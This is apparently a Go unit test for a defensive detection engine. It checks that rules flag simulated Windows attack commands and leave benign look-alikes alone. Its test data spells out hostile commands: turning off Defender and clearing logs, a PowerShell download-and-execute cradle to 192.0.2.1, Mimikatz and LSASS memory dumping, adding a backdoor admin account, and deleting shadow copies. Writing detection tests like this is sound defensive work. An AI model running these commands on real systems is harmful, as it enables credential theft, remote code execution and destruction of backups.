package detect

import (
	"testing"
	"time"

	"github.com/sjgmdcx/artexxetra/defensive/internal/event"
)

func TestWindowsCommands(t *testing.T) {
	s := opened(t)
	at := time.Now().Add(-10 * time.Minute)
	run := func(machine, program, command string) event.Event {
		kind := event.Process
		if program == "" {
			kind, program = event.Script, "powershell.exe"
		}
		return event.Event{Time: at, Kind: event.KindHost, Host: machine, Activity: &event.Activity{Type: kind, Program: program, Command: command}}
	}
	// One machine for each thing, named for the rule that should notice it.
	attacks := map[string][]event.Event{
		endpointTampering: {run("t1", "powershell.exe", `Set-MpPreference -DisableRealtimeMonitoring $true`), run("t2", `C:\Windows\System32\sc.exe`, `sc stop WinDefend`),
			run("t3", "", `Add-MpPreference -ExclusionPath C:\x`), run("t4", "wevtutil.exe", `wevtutil cl Security`)},
		powershellAbuse: {run("p1", "powershell.exe", `powershell -c "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')"`), run("p2", "", `Invoke-Mimikatz -DumpCreds`)},
		remoteCommand:   {run("r1", "cmd.exe", `cmd.exe /Q /c whoami 1> \\127.0.0.1\ADMIN$\__1795706819.9 2>&1`)},
		secretRead:      {run("s1", "rundll32.exe", `rundll32 C:\Windows\System32\comsvcs.dll, MiniDump 612 c:\t.dmp full`), run("s2", "", `vaultcmd /list`)},
		newStartup:      {run("j1", "schtasks.exe", `schtasks /create /tn x /tr c:\x.exe /sc minute`)},
		newLogin:        {run("l1", "net.exe", `net user helper Passw0rd! /add`)},
		gainedRoot:      {run("g1", "net.exe", `net localgroup administrators helper /add`)},
		coverTracks:     {run("c1", "vssadmin.exe", `vssadmin delete shadows /all /quiet`)},
		attackTool:      {run("a1", `C:\tools\artex.exe`, `artex.exe serve`)},
	}
	ordinary := []event.Event{
		run("ok", "powershell.exe", `Set-MpPreference -DisableRealtimeMonitoring $false`), run("ok", "sc.exe", `sc query WinDefend`),
		run("ok", "", `Invoke-WebRequest https://example.com/report.csv -OutFile r.csv`), run("ok", "net.exe", `net user`),
		run("ok", "schtasks.exe", `schtasks /query`), run("ok", "", `Get-MpPreference | Select ExclusionPath`), run("ok", "net.exe", `net localgroup administrators`),
	}
	all := ordinary
	for _, events := range attacks {
		all = append(all, events...)
	}
	found := map[string]map[string]bool{}
	for _, d := range checkEvents(t, s, all...) {
		if found[d.Machine] == nil {
			found[d.Machine] = map[string]bool{}
		}
		found[d.Machine][d.Rule] = true
	}
	for rule, events := range attacks {
		for _, e := range events {
			if !found[e.Host][rule] {
				t.Errorf("%s missed %s", rule, e.Activity.Command)
			}
		}
	}
	if len(found["ok"]) > 0 {
		t.Errorf("ordinary commands were flagged: %v", found["ok"])
	}
}
